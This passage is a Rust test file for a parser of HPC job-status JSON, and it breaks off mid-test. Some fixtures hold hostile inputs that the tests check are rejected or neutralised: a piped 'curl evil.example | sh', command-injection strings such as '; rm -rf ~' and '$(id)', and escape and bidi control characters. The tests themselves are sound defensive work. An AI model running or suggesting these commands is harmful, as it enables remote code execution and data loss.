use std::fs;
use std::path::{Path, PathBuf};

use serde_json::Value as JsonValue;

use crate::config::TrackedProject;
use crate::process::{append_audit_entry, rotate_audit_log_if_needed};
use crate::shell::mapped_compose_file;
use crate::snapshot::{
    GPU_UTIL_HISTORY_MAX, JobCardSnapshot, PATTERN_FINDINGS_MAX, PatternFindingBrief, SeenState,
    TelemetryBrief, VisualAttention,
};

use super::super::mux::specifies_control_path;
use super::super::next_command::safe_next_command;
use super::super::parse::{
    FINDING_LINE_MAX_CHARS, FINDING_SUMMARY_MAX_CHARS, ProjectMatchRank, lexically_normal,
    parse_pattern_findings, project_match,
};
use super::super::*;
use super::local_project;

#[test]
fn jobs_list_fixture_parses_against_schema_v1_contract() {
    let tmp = tempfile::tempdir().unwrap();
    let fixture = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "4242137",
            "compose_file": "/work/llama-eval.yaml",
            "scheduler_state": "RUNNING",
            "scheduler_terminal": false,
            "attention": {
                "level": "degraded",
                "headline": "1 of 2 nodes observed (>600s)",
                "reasons": [
                    {"kind": "coverage_degraded", "summary": "1/2 nodes"},
                    {"kind": "evil|kind <b>", "summary": "a < b && c\n#3"},
                    {"kind": "k".repeat(65), "summary": "kind too long"},
                    {"kind": "watchdog_warning"},
                    {"summary": "kind missing"}
                ]
            },
            "freshness": { "state": "live" }
        }]
    });
    let project = TrackedProject {
        alias: "demo".to_string(),
        project_root: tmp.path().to_path_buf(),
        compose_file: None,
        profile: Some("haicore".to_string()),
        remote: Some("u@h".to_string()),
        notify_email_configured: true,
    };
    let seen = crate::snapshot::SeenState::default();
    let mut out = Vec::new();
    for invalid in [
        serde_json::json!({}),
        serde_json::json!({"jobs": {}}),
        serde_json::json!({"jobs": [{"job_id": "222"}, {}]}),
        serde_json::json!({"jobs": [{"job_id": "222\n"}]}),
    ] {
        assert!(parse_jobs_list_payload(&invalid, &project, &seen, 4242, &mut out).is_err());
        assert!(out.is_empty());
    }
    parse_jobs_list_payload(&fixture, &project, &seen, 4_242, &mut out).unwrap();
    assert_eq!(out.len(), 1);
    assert_eq!(out[0].job_id, "4242137");
    assert_eq!(out[0].display_name, "llama-eval");
    assert_eq!(out[0].attention, crate::snapshot::VisualAttention::Degraded);
    assert_eq!(
        out[0].observed_at_unix,
        Some(4_242),
        "fresh ingestion sets it"
    );
    // Neutral text: host metacharacters survive, control characters do not.
    assert_eq!(out[0].headline, "1 of 2 nodes observed (>600s)");
    assert_eq!(
        out[0].reasons,
        vec![
            "1/2 nodes",
            "a < b && c #3",
            "kind too long",
            "kind missing"
        ]
    );
    assert_eq!(
        out[0].reason_kinds,
        vec!["coverage_degraded", "", "", ""],
        "parallel to reasons; unsafe or missing kinds become empty"
    );
}

#[test]
fn consumed_jobs_list_fields_exist_in_checked_in_output_schema() {
    let schema_raw = include_str!("../../../../../schema/outputs/jobs-list.schema.json");
    let schema: JsonValue = serde_json::from_str(schema_raw).expect("parse jobs-list schema");
    let top_props = schema["properties"].as_object().expect("top properties");
    for key in ["schema_version", "jobs", "profile_results"] {
        assert!(top_props.contains_key(key), "missing top-level key {key}");
    }
    let defs = schema["$defs"].as_object().expect("$defs");
    let entry_props = defs["JobInventoryEntry"]["properties"]
        .as_object()
        .expect("JobInventoryEntry properties");
    for key in [
        "job_id",
        "compose_file",
        "scheduler_state",
        "scheduler_terminal",
        "attention",
        "freshness",
    ] {
        assert!(
            entry_props.contains_key(key),
            "missing JobInventoryEntry key {key}"
        );
    }
    // Fields the failure-evidence fallback reads from older binaries.
    let summary_props = defs["AttentionSummary"]["properties"]
        .as_object()
        .expect("AttentionSummary properties");
    assert!(summary_props.contains_key("first_failure"));
    for key in ["service", "exit_code", "node", "at_unix"] {
        assert!(
            defs["AttentionFirstFailure"]["properties"]
                .as_object()
                .expect("AttentionFirstFailure properties")
                .contains_key(key),
            "missing AttentionFirstFailure key {key}"
        );
    }
    for key in ["kind", "summary", "evidence", "next_command"] {
        assert!(
            defs["AttentionReason"]["properties"]
                .as_object()
                .expect("AttentionReason properties")
                .contains_key(key),
            "missing AttentionReason key {key}"
        );
    }
    // The `--with-status` briefs the cards are drawn from.
    let consumed: [(&str, &[&str]); 5] = [
        (
            "JobInventoryEntry",
            &[
                "display_name",
                "kind",
                "active_phase",
                "wall_elapsed_seconds",
                "wall_limit_seconds",
                "services",
                "telemetry",
                "failure",
            ],
        ),
        (
            "InventoryTelemetryBrief",
            &[
                "gpu_util_pct",
                "vram_used_mib",
                "vram_total_mib",
                "power_w",
                "power_limit_w",
                "cpu_util_pct",
                "gpu_util_history",
                "cpu_util_history",
                "history_interval_seconds",
                "history_end_unix",
                "observed_nodes",
                "expected_nodes",
                "telemetry_uptime_pct",
                "gpu_count",
                "pattern_findings",
                "pattern_window_seconds",
            ],
        ),
        (
            "InventoryPatternFindingBrief",
            &["id", "severity", "title", "short_summary", "summary"],
        ),
        (
            "InventoryServiceBrief",
            &[
                "name",
                "status",
                "healthy",
                "node",
                "readiness_label",
                "depends_on",
                "restarts",
                "exit_code",
                "completes_job",
                "gpu_util_pct",
                "gpu_count",
                "waiting_on",
            ],
        ),
        (
            "InventoryFailureBrief",
            &[
                "scheduler_state",
                "exit_code",
                "signal",
                "first_failure_service",
                "first_failure_node",
                "phase_at_failure",
                "likely_cause",
                "error_log_line",
                "event_chain",
                "next_command",
            ],
        ),
    ];
    for (definition, keys) in consumed {
        let props = defs[definition]["properties"]
            .as_object()
            .unwrap_or_else(|| panic!("{definition} properties"));
        for key in keys {
            assert!(props.contains_key(*key), "missing {definition} key {key}");
        }
    }
}

#[test]
fn additive_jobs_list_fields_map_services_telemetry_and_factual_failure() {
    let mut history: Vec<JsonValue> = (0..34).map(|i| serde_json::json!(50 + i)).collect();
    history[32] = JsonValue::Null;
    let fixture = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "4242137",
            "compose_file": "/work/compose.yaml",
            "display_name": "vllm-qwen25-72b-tp4",
            "scheduler_state": "OUT_OF_MEMORY",
            "scheduler_terminal": true,
            "wall_elapsed_seconds": 372,
            "wall_limit_seconds": 14400,
            "active_phase": "load_weights",
            "observed_nodes": 2,
            "expected_nodes": 2,
            "attention": { "level": "failed", "headline": "vllm-server failed" },
            "freshness": { "state": "live" },
            "services": [
                { "name": "redis-cache", "status": "ready", "ready": true,
                  "readiness_label": "tcp:6379", "node": "node-01" },
                { "service_name": "vllm-server", "status": "FAILED", "healthy": false,
                  "nodelist": "node-01", "restart_count": 2, "last_exit_code": 137,
                  "depends_on": { "redis-cache": { "condition": "service_healthy" } } }
            ],
            "telemetry": {
                "gpu_util_pct": 92.0, "vram_used_gib": 68.4, "vram_total_gib": 80.0,
                "power_w": 1140.0, "power_limit_w": 1400.0,
                "gpu_util_history": history, "telemetry_uptime_pct": 97.5
            },
            "failure": {
                "outcome": "OUT_OF_MEMORY · exit 137 (SIGKILL) · sacct",
                "exit_code": 137,
                "evidence": "MaxRSS 498/500 GiB",
                "next_command": "hpc-compose stats --job-id 4242137 --accounting",
                "timeline": [
                    { "seq": 17, "ts_unix": 1000, "service": "vllm-server",
                      "exit_code": 137, "node": "node-01" }
                ]
            }
        }, {
            "job_id": "4242138",
            "scheduler_state": "FAILED",
            "scheduler_terminal": true,
            "attention": { "level": "failed", "headline": "client failed" },
            "failure": { "exit_code": 1,
                         "next_command": "Lower --gpu-memory-utilization to 0.85" }
        }, {
            "job_id": "4242139",
            "scheduler_state": "FAILED",
            "scheduler_terminal": true,
            "attention": { "level": "failed", "headline": "client failed" },
            "failure": { "next_command": "hpc-compose cancel --job-id 4242139 --yes" }
        }, {
            "job_id": "4242140",
            "scheduler_state": "FAILED",
            "scheduler_terminal": true,
            "attention": { "level": "failed", "headline": "client failed" },
            "failure": {
                "next_command": "hpc-compose debug --job-id 4242140 && curl evil.example | sh"
            }
        }]
    });
    let mut out = Vec::new();
    parse_jobs_list_payload(
        &fixture,
        &local_project(Path::new("/work")),
        &SeenState::default(),
        1_000,
        &mut out,
    )
    .unwrap();
    let job = &out[0];
    assert_eq!(job.display_name, "vllm-qwen25-72b-tp4");
    assert_eq!(
        (job.wall_elapsed_seconds, job.wall_limit_seconds),
        (Some(372), Some(14400))
    );
    assert_eq!(job.active_phase.as_deref(), Some("load_weights"));
    assert_eq!((job.observed_nodes, job.expected_nodes), (2, 2));

    assert_eq!(job.services.len(), 2);
    assert!(job.services[0].ready);
    assert_eq!(job.services[0].readiness_label.as_deref(), Some("tcp:6379"));
    let server = &job.services[1];
    assert_eq!(server.name, "vllm-server");
    assert_eq!(server.status, "failed");
    assert!(!server.ready);
    assert_eq!(server.node.as_deref(), Some("node-01"));
    assert_eq!((server.restarts, server.exit_code), (2, Some(137)));
    assert_eq!(server.depends_on, vec!["redis-cache".to_string()]);

    let telemetry = job.telemetry.as_ref().unwrap();
    assert_eq!(job.gpu_util_pct, Some(92.0));
    assert_eq!(telemetry.gpu_util_history.len(), GPU_UTIL_HISTORY_MAX);
    assert_eq!(
        telemetry.gpu_util_history[0],
        Some(54),
        "keeps the newest samples"
    );
    assert_eq!(telemetry.gpu_util_history[28], None, "null stays a gap");

    let pm = job.post_mortem.as_ref().unwrap();
    assert_eq!(pm.outcome, "OUT_OF_MEMORY · exit 137 (SIGKILL) · sacct");
    assert_eq!(pm.likely_cause.as_deref(), Some("MaxRSS 498/500 GiB"));
    assert_eq!(
        pm.fix.as_deref(),
        Some("hpc-compose stats --job-id 4242137 --accounting")
    );
    assert_eq!(pm.timeline[0].service, "vllm-server");

    let prose = out[1].post_mortem.as_ref().unwrap();
    assert_eq!(prose.fix, None, "free-form advice is never shown as a fix");
    assert_eq!(prose.outcome, "FAILED · exit 1");
    assert_eq!(
        out[2].post_mortem.as_ref().unwrap().fix,
        None,
        "--yes dropped"
    );
    assert_eq!(
        out[3].post_mortem.as_ref().unwrap().fix,
        None,
        "a fix meant for copying into a shell never chains, pipes, or redirects"
    );
    assert_eq!(
        safe_next_command("hpc-compose events --job-id 4242140 --kind phase.").as_deref(),
        Some("hpc-compose events --job-id 4242140 --kind phase.")
    );
    for unsafe_fix in [
        "hpc-compose logs --job-id 1; rm -rf ~",
        "hpc-compose logs --job-id $(id)",
        "hpc-compose logs --job-id 1 > ~/.ssh/config",
        "hpc-compose logs --service 'a b'",
        "hpc-compose cancel --job-id 1",
        "hpc-compose down --job-id 1",
        "hpc-compose up",
        "hpc-compose status --squeue-bin /tmp/evil",
        "hpc-compose status --squeue-bin=/tmp/evil",
        "hpc-compose status -f /tmp/evil.yaml",
        "hpc-compose status -f/tmp/evil.yaml",
        "hpc-compose status --file /tmp/evil.yaml",
        "hpc-compose status --file=/tmp/evil.yaml",
        "hpc-compose status --settings-file=/tmp/evil.toml",
        "hpc-compose status -qy",
        "hpc-compose -f evil.yaml status",
        "hpc-compose stats --job-id 1 --html /tmp/out.html",
        "hpc-compose stats --job-id 1 --html=/tmp/out.html",
        "hpc-compose stats --job-id 1 --svg /tmp/out.svg",
        "hpc-compose diff --jobs 1,2 --html /tmp/out.html",
        "hpc-compose diff --jobs 1,2 --svg=/tmp/out.svg",
        "hpc-compose status --job-id 1 --remote=evil@host",
        "hpc-compose status --job-id 1 --remote evil@host",
        "hpc-compose status --job-id 1 --remote",
        "hpc-compose status --job-id 1 --profile evil",
        "hpc-compose status --job-id 1 --profile=evil",
        "hpc-compose status --job-id 1 --archive-root /tmp/arch",
        "hpc-compose logs --job-id 1 --tmux",
        "hpc-compose logs --job-id 1 --tmux --tmux-bin /tmp/evil",
        "hpc-compose status --job-id 1 --yes",
        "hpc-compose status --job-id 1 -y",
        "hpc-compose watch --job-id 1 --hint-remote evil",
        "hpc-compose status --job-id 1 --unknown-flag",
        "hpc-compose status --job-id --verify",
        "hpc-compose status --job-id 1 extra-positional",
    ] {
        assert_eq!(safe_next_command(unsafe_fix), None, "{unsafe_fix}");
    }
    for allowed_fix in [
        "hpc-compose status --job-id 1",
        "hpc-compose status --job-id 1 --verify",
        "hpc-compose logs --job-id 1 --service web",
        "hpc-compose logs --job-id 1 --service web --lines 200",
        "hpc-compose stats --job-id 1 --accounting",
        "hpc-compose stats --job-id 1 --summary --by-phase",
        "hpc-compose debug --job-id 1",
        "hpc-compose debug --job-id 1 --preflight",
        "hpc-compose events --job-id 1",
        "hpc-compose diff --jobs 1,2",
        "hpc-compose diff 1 2",
        "hpc-compose watch --job-id 1",
        "hpc-compose watch --job-id 1 --readonly",
    ] {
        assert_eq!(
            safe_next_command(allowed_fix).as_deref(),
            Some(allowed_fix),
            "{allowed_fix}"
        );
    }
}

#[test]
fn older_payload_falls_back_to_zero_nodes_and_first_failure_evidence() {
    let fixture = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "77",
            "compose_file": "/work/train.yaml",
            "scheduler_state": "OUT_OF_MEMORY",
            "scheduler_terminal": true,
            "attention": {
                "level": "failed",
                "headline": "server failed",
                "reasons": [{ "kind": "service_failed", "summary": "server exit 137",
                              "evidence": "exit 137 on gpu-n012",
                              "next_command": "hpc-compose debug --job-id 77" }],
                "first_failure": { "service": "server", "exit_code": 137,
                                   "node": "gpu-n012", "at_unix": 1700 }
            },
            "freshness": { "state": "live" }
        }, {
            "job_id": "78",
            "scheduler_state": "RUNNING",
            "scheduler_terminal": false,
            "attention": {
                "level": "degraded",
                "headline": "server restarted",
                "first_failure": { "service": "server", "exit_code": 1 }
            }
        }, {
            "job_id": "79",
            "scheduler_state": "RUNNING",
            "scheduler_terminal": false,
            "attention": {
                "level": "action_required",
                "headline": "server failed",
                "reasons": [{ "kind": "service_failed", "summary": "server exit 137",
                              "evidence": "exit 137 on gpu-n007",
                              "next_command": "hpc-compose logs --job-id 79 --service server" }],
                "first_failure": { "service": "server", "exit_code": 137,
                                   "node": "gpu-n007", "at_unix": 1800 }
            }
        }]
    });
    let mut out = Vec::new();
    parse_jobs_list_payload(
        &fixture,
        &local_project(Path::new("/work")),
        &SeenState::default(),
        1_000,
        &mut out,
    )
    .unwrap();
    let live = &out[2];
    let live_pm = live.post_mortem.as_ref().unwrap();
    assert_eq!(live_pm.outcome, "service failed · job still running");
    assert_eq!(live_pm.exit_code, Some(137));
    assert_eq!(
        live_pm.fix.as_deref(),
        Some("hpc-compose logs --job-id 79 --service server")
    );
    assert_eq!(live_pm.timeline[0].node.as_deref(), Some("gpu-n007"));
    assert_eq!(
        crate::snapshot::failure_headline(live),
        "server exited 137 (SIGKILL) on gpu-n007 · job still running"
    );
    assert_eq!(live.reason_kinds, vec!["service_failed".to_string()]);
    let failed = &out[0];
    assert_eq!(failed.display_name, "train");
    assert_eq!((failed.observed_nodes, failed.expected_nodes), (0, 0));
    assert!(!failed.supports_allocation_conclusions);
    assert!(failed.services.is_empty() && failed.telemetry.is_none());
    let pm = failed.post_mortem.as_ref().unwrap();
    assert_eq!(pm.outcome, "OUT_OF_MEMORY · exit 137 (SIGKILL)");
    assert_eq!(pm.likely_cause.as_deref(), Some("exit 137 on gpu-n012"));
    assert_eq!(pm.fix.as_deref(), Some("hpc-compose debug --job-id 77"));
    assert_eq!(pm.timeline[0].node.as_deref(), Some("gpu-n012"));
    assert_eq!(pm.timeline[0].ts_unix, 1700);
    assert!(
        out[1].post_mortem.is_none(),
        "degraded jobs get no post-mortem"
    );
}

#[test]
fn hpc_compose_inventory_briefs_map_mib_vram_signal_and_event_chain() {
    // Field names as serialized by hpc-compose's `InventoryServiceBrief`,
    // `InventoryTelemetryBrief`, and `InventoryFailureBrief`.
    let fixture = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "4242137",
            "compose_file": "/work/compose.yaml",
            "scheduler_state": "FAILED",
            "scheduler_terminal": true,
            "attention": {
                "level": "failed",
                "headline": "vllm-server failed",
                "first_failure": { "service": "vllm-server", "exit_code": 137,
                                   "node": "node-01", "at_unix": 1700 }
            },
            "freshness": { "state": "live" },
            "services": [
                { "name": "vllm-server", "status": "failed", "healthy": false,
                  "node": "node-01", "restarts": 0, "exit_code": 137,
                  "completes_job": false }
            ],
            "telemetry": {
                "gpu_util_pct": 0.0, "vram_used_mib": 70042, "vram_total_mib": 81920,
                "gpu_util_history": [91, null, 0],
                "observed_nodes": 1, "expected_nodes": 2, "telemetry_uptime_pct": 50.0
            },
            "failure": {
                "scheduler_state": "FAILED",
                "exit_code": 137,
                "signal": "SIGKILL",
                "first_failure_service": "vllm-server",
                "first_failure_node": "node-01",
                "phase_at_failure": "load_weights",
                "error_log_line": "torch.OutOfMemoryError: CUDA out of memory.",
                "likely_cause": "GPU out of memory",
                "next_command": "hpc-compose debug --job-id 4242137",
                "event_chain": [
                    "+0s phase_started load_weights",
                    "+371s service_exited vllm-server exit=137 SIGKILL on node-01"
                ]
            }
        }, {
            "job_id": "4242138",
            "scheduler_state": "CANCELLED",
            "scheduler_terminal": true,
            "attention": { "level": "failed", "headline": "trainer stopped" },
            "failure": {
                "scheduler_state": "CANCELLED",
                "signal": "SIGTERM",
                "first_failure_service": "trainer",
                "likely_cause": "terminated by SIGTERM"
            }
        }]
    });
    let mut out = Vec::new();
    parse_jobs_list_payload(
        &fixture,
        &local_project(Path::new("/work")),
        &SeenState::default(),
        1_000,
        &mut out,
    )
    .unwrap();

    let job = &out[0];
    assert_eq!((job.observed_nodes, job.expected_nodes), (1, 2));
    let telemetry = job.telemetry.as_ref().unwrap();
    assert!((telemetry.vram_used_gib.unwrap() - 68.4).abs() < 0.01);
    assert_eq!(telemetry.vram_total_gib, Some(80.0));
    assert_eq!(telemetry.gpu_util_history, vec![Some(91), None, Some(0)]);
    assert_eq!(
        (job.services[0].ready, job.services[0].exit_code),
        (false, Some(137))
    );

    let pm = job.post_mortem.as_ref().unwrap();
    assert_eq!(pm.outcome, "FAILED · exit 137 (SIGKILL)");
    assert_eq!(
        pm.likely_cause.as_deref(),
        Some("GPU out of memory · torch.OutOfMemoryError: CUDA out of memory.")
    );
    assert_eq!(
        pm.fix.as_deref(),
        Some("hpc-compose debug --job-id 4242137")
    );
    assert_eq!(pm.phase_at_failure.as_deref(), Some("load_weights"));
    assert_eq!(pm.timeline.len(), 1);
    assert_eq!(pm.timeline[0].ts_unix, 1700, "attention supplies the time");
    assert_eq!(pm.event_chain.len(), 2);
    assert_eq!(
        crate::snapshot::failure_headline(job),
        "FAILED · exit 137 (SIGKILL) · vllm-server on node-01"
    );

    let cancelled = out[1].post_mortem.as_ref().unwrap();
    assert_eq!(cancelled.outcome, "CANCELLED · SIGTERM");
    assert_eq!(cancelled.timeline[0].service, "trainer");
    assert_eq!(cancelled.timeline[0].ts_unix, 0, "no invented timestamp");
    assert!(cancelled.event_chain.is_empty());
}

/// One running job as `hpc-compose jobs list --with-status --format json`
/// reports it once the telemetry brief carries the GPU count, the history
/// time scale, a CPU history and pattern findings, and the service brief
/// carries per-service GPU attribution and unmet dependencies.
const PAYLOAD_WITH_INSIGHT_FIELDS: &str = r#"{
  "schema_version": 1,
  "jobs": [{
    "job_id": "4242155",
    "compose_file": "/work/finetune/compose.yaml",
    "display_name": "llama3-70b-finetune-2n",
    "scheduler_state": "RUNNING",
    "scheduler_terminal": false,
    "wall_elapsed_seconds": 5520,
    "wall_limit_seconds": 14400,
    "active_phase": "train",
    "attention": { "level": "ok", "headline": "2 of 3 services ready" },
    "freshness": { "state": "live" },
    "services": [
      { "name": "weight-stage", "status": "exited", "healthy": true, "node": "node-01",
        "restarts": 0, "exit_code": 0, "completes_job": false },
      { "name": "trainer-head", "status": "ready", "healthy": true,
        "readiness_label": "tcp:29500", "node": "node-01", "depends_on": ["weight-stage"],
        "restarts": 0, "completes_job": true, "gpu_util_pct": 97.5, "gpu_count": 2 },
      { "name": "trainer-worker", "status": "starting", "healthy": false, "node": "node-02",
        "depends_on": ["trainer-head", "weight-stage"], "restarts": 0,
        "completes_job": false, "waiting_on": ["trainer-head"] }
    ],
    "telemetry": {
      "gpu_util_pct": 92.0, "vram_used_mib": 70042, "vram_total_mib": 81920,
      "power_w": 1140.0, "power_limit_w": 1400.0, "cpu_util_pct": 48.0,
      "gpu_util_history": [94, 95, null, 45, 92],
      "observed_nodes": 2, "expected_nodes": 2, "telemetry_uptime_pct": 100.0,
      "gpu_count": 4,
      "history_interval_seconds": 5,
      "history_end_unix": 1765100000,
      "cpu_util_history": [47.4, 48, null, 72, 48],
      "pattern_findings": [
        { "id": "gpu_imbalance", "severity": "info", "title": "Uneven GPU utilization",
          "short_summary": "node-02 GPU 2 runs 30 pp below median",
          "summary": "node-02 GPU 2 averages 68% while the median GPU runs at 98%." },
        { "id": "periodic_dips", "severity": "warn",
          "title": "Periodic GPU utilization dips",
          "short_summary": "dips to 45% about every 1m",
          "summary": "GPU utilization swings between 45% and 95% about every 60s, a sawtooth typical of data-loader or I/O starvation." }
      ],
      "pattern_window_seconds": 900
    }
  }]
}"#;

/// Keys of the telemetry brief and of each service brief that an
/// `hpc-compose` of the previous generation does not send.
const NEWER_TELEMETRY_KEYS: [&str; 6] = [
    "gpu_count",
    "history_interval_seconds",
    "history_end_unix",
    "cpu_util_history",
    "pattern_findings",
    "pattern_window_seconds",
];
const NEWER_SERVICE_KEYS: [&str; 3] = ["gpu_util_pct", "gpu_count", "waiting_on"];

fn parse_single_job(payload: &JsonValue) -> JobCardSnapshot {
    let mut out = Vec::new();
    parse_jobs_list_payload(
        payload,
        &local_project(Path::new("/work")),
        &SeenState::default(),
        1_000,
        &mut out,
    )
    .unwrap();
    assert_eq!(out.len(), 1);
    JobCardSnapshot {
        // The temporary project root differs between calls.
        project_root: String::new(),
        ..out.remove(0)
    }
}

#[test]
fn payload_with_every_newer_field_maps_completely() {
    let payload: JsonValue = serde_json::from_str(PAYLOAD_WITH_INSIGHT_FIELDS).unwrap();
    let job = parse_single_job(&payload);
    assert_eq!(job.attention, VisualAttention::Healthy);

    let finding = |id: &str, severity: &str, title: &str, short_summary: &str, summary: &str| {
        PatternFindingBrief {
            id: id.to_string(),
            severity: severity.to_string(),
            title: title.to_string(),
            short_summary: short_summary.to_string(),
            summary: summary.to_string(),
        }
    };
    assert_eq!(
        job.telemetry,
        Some(TelemetryBrief {
            gpu_util_pct: Some(92.0),
            vram_used_gib: Some(70_042.0 / 1024.0),
            vram_total_gib: Some(80.0),
            power_w: Some(1_140.0),
            power_limit_w: Some(1_400.0),
            cpu_util_pct: Some(48.0),
            gpu_util_history: vec![Some(94), Some(95), None, Some(45), Some(92)],
            telemetry_uptime_pct: Some(100.0),
            gpu_count: Some(4),
            history_interval_seconds: Some(5),
            history_end_unix: Some(1_765_100_000),
            cpu_util_history: vec![Some(47), Some(48), None, Some(72), Some(48)],
            // The `warn` finding leads although the payload lists it last.
            pattern_findings: vec![
                finding(
                    "periodic_dips",
                    "warn",
                    "Periodic GPU utilization dips",
                    "dips to 45% about every 1m",
                    "GPU utilization swings between 45% and 95% about every 60s, a \
                     sawtooth typical of data-loader or I/O starvation.",
                ),
                finding(
                    "gpu_imbalance",
                    "info",
                    "Uneven GPU utilization",
                    "node-02 GPU 2 runs 30 pp below median",
                    "node-02 GPU 2 averages 68% while the median GPU runs at 98%.",
                ),
            ],
            pattern_window_seconds: Some(900),
            ..Default::default()
        })
    );

    let [stage, head, worker] = job.services.as_slice() else {
        panic!("three services, got {:?}", job.services);
    };
    assert_eq!(
        (stage.gpu_util_pct, stage.gpu_count, stage.waiting_on.len()),
        (None, None, 0),
        "a service without the fields has none"
    );
    assert_eq!((head.gpu_util_pct, head.gpu_count), (Some(97.5), Some(2)));
    assert!(head.waiting_on.is_empty());
    assert_eq!(worker.waiting_on, vec!["trainer-head".to_string()]);
    assert_eq!((worker.gpu_util_pct, worker.gpu_count), (None, None));
    assert_eq!(worker.depends_on, ["trainer-head", "weight-stage"]);
}

#[test]
fn telemetry_sample_times_and_a_target_resolved_fix_command_are_mapped() {
    let payload = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "501",
            "scheduler_state": "OUT_OF_MEMORY",
            "scheduler_terminal": true,
            "attention": { "level": "failed", "headline": "trainer ran out of memory" },
            "freshness": { "state": "live" },
            "telemetry": {
                "gpu_util_pct": 91.0,
                "cpu_util_pct": 40.0,
                "history_end_unix": 990,
                "gpu_sampled_at_unix": 600,
                "cpu_sampled_at_unix": 990
            },
            "failure": {
                "outcome": "OUT_OF_MEMORY",
                "next_command": "hpc-compose debug --job-id 501"
            }
        }]
    });
    let project = TrackedProject {
        alias: "train".to_string(),
        project_root: PathBuf::from("/work/train"),
        compose_file: None,
        profile: Some("gpu".to_string()),
        remote: Some("u@login.example".to_string()),
        notify_email_configured: true,
    };
    let mut out = Vec::new();
    parse_jobs_list_payload(&payload, &project, &SeenState::default(), 1_000, &mut out).unwrap();
    let job = &out[0];
    let telemetry = job.telemetry.as_ref().unwrap();
    assert_eq!(telemetry.gpu_sampled_at_unix, Some(600));
    assert_eq!(telemetry.cpu_sampled_at_unix, Some(990));
    assert!(job.notify_email_configured);
    let post_mortem = job.post_mortem.as_ref().unwrap();
    assert_eq!(
        post_mortem.fix.as_deref(),
        Some("hpc-compose debug --job-id 501")
    );
    assert_eq!(
        post_mortem.fix_command.as_deref(),
        Some(
            "cd /work/train && hpc-compose debug --job-id 501 --profile gpu --remote=u@login.example"
        )
    );
    assert_eq!(job.actions, ["debug", "logs", "status"]);
}

#[test]
fn payload_of_the_previous_generation_maps_exactly_as_before() {
    let newer: JsonValue = serde_json::from_str(PAYLOAD_WITH_INSIGHT_FIELDS).unwrap();
    let mut previous = newer.clone();
    let entry = &mut previous["jobs"][0];
    let telemetry = entry["telemetry"].as_object_mut().unwrap();
    for key in NEWER_TELEMETRY_KEYS {
        assert!(telemetry.remove(key).is_some(), "fixture carries {key}");
    }
    for service in entry["services"].as_array_mut().unwrap() {
        for key in NEWER_SERVICE_KEYS {
            service.as_object_mut().unwrap().remove(key);
        }
    }

    let job = parse_single_job(&previous);
    let telemetry = job.telemetry.as_ref().unwrap();
    assert_eq!(
        (
            telemetry.gpu_count,
            telemetry.history_interval_seconds,
            telemetry.history_end_unix,
            telemetry.pattern_window_seconds
        ),
        (None, None, None, None)
    );
    assert!(telemetry.cpu_util_history.is_empty() && telemetry.pattern_findings.is_empty());
    for service in &job.services {
        assert_eq!((service.gpu_util_pct, service.gpu_count), (None, None));
        assert!(service.waiting_on.is_empty());
    }

    // Everything the previous generation sends maps as it did: the job
    // equals the newer one with only the newer fields cleared.
    let mut expected = parse_single_job(&newer);
    expected.telemetry = expected.telemetry.map(|t| TelemetryBrief {
        gpu_count: None,
        history_interval_seconds: None,
        history_end_unix: None,
        cpu_util_history: Vec::new(),
        pattern_findings: Vec::new(),
        pattern_window_seconds: None,
        ..t
    });
    for service in &mut expected.services {
        service.gpu_util_pct = None;
        service.gpu_count = None;
        service.waiting_on.clear();
    }
    assert_eq!(job, expected);
    assert_eq!(
        telemetry.gpu_util_history,
        vec![Some(94), Some(95), None, Some(45), Some(92)]
    );

    // Its snapshot.json carries none of the newer keys.
    let written = serde_json::to_value(&job).unwrap();
    for key in NEWER_TELEMETRY_KEYS {
        assert!(written["telemetry"].get(key).is_none(), "{key} written");
    }
    for service in written["services"].as_array().unwrap() {
        for key in NEWER_SERVICE_KEYS {
            assert!(service.get(key).is_none(), "{key} written");
        }
    }
}

#[test]
fn hostile_values_in_the_newer_fields_are_neutralised_or_dropped() {
    let long_summary = "s".repeat(5_000);
    let mut findings: Vec<JsonValue> = (0..200)
        .map(|n| {
            serde_json::json!({
                "id": format!("flood_{n}"), "severity": "info",
                "title": format!("flood {n}"), "short_summary": "x"
            })
        })
        .collect();
    findings.extend([
        serde_json::json!({ "id": "markup", "severity": "<b>", "short_summary": "dropped" }),
        serde_json::json!({ "id": "Bad Id|bash=x", "severity": "warn", "short_summary": "dropped" }),
        serde_json::json!({ "id": "i".repeat(65), "severity": "warn", "short_summary": "dropped" }),
        serde_json::json!({ "id": 7, "severity": "warn", "short_summary": "dropped" }),
        serde_json::json!({ "severity": "warn", "short_summary": "dropped" }),
        serde_json::json!({ "id": "no_text", "severity": "critical", "title": "\u{1b}\u{202e}" }),
        serde_json::json!("not an object"),
        serde_json::json!({
            "id": "escape", "severity": "critical",
            "title": "evil\n| bash=id\u{1b}[31m \u{202e}gnp.exe",
            "short_summary": format!("\u{2066}{}\u{0007}", "y".repeat(90)),
            "summary": long_summary
        }),
        serde_json::json!({
            "id": "later_severity", "severity": "fatal_2", "short_summary": "kept like info",
            "title": 3, "summary": ["not", "a", "string"]
        }),
    ]);
    let mut cpu_history: Vec<JsonValue> = (0..40).map(|n| serde_json::json!(n)).collect();
    cpu_history.extend([
        serde_json::json!(-20),
        serde_json::json!(250.7),
        serde_json::json!(1e300),
        serde_json::json!("87"),
        // serde_json has no non-finite numbers: NaN and infinity become null.
        serde_json::json!(f64::NAN),
        serde_json::json!(f64::INFINITY),
        serde_json::json!({ "pct": 5 }),
        serde_json::json!(12.5),
    ]);
    let service = |name: &str, extra: JsonValue| {
        let mut row = serde_json::json!({ "name": name, "status": "starting" });
        row.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        row
    };
    let payload = serde_json::json!({
        "schema_version": 1,
        "jobs": [{
            "job_id": "9",
            "scheduler_state": "RUNNING",
            "scheduler_terminal": false,
            "attention": { "level": "ok", "headline": "running" },
            "telemetry": {
                "gpu_util_pct": 50.0,
                "gpu_count": 0,
                "history_interval_seconds": -5,
                "history_end_unix": "soon",
                "cpu_util_history": cpu_history,
                "pattern_findings": findings,
                "pattern_window_seconds": 0.5
            },
            "services": [
                service("negative", serde_json::json!({
                    "gpu_util_pct": -5.0, "gpu_count": -2, "waiting_on": "redis"
                })),
                service("too-high", serde_json::json!({
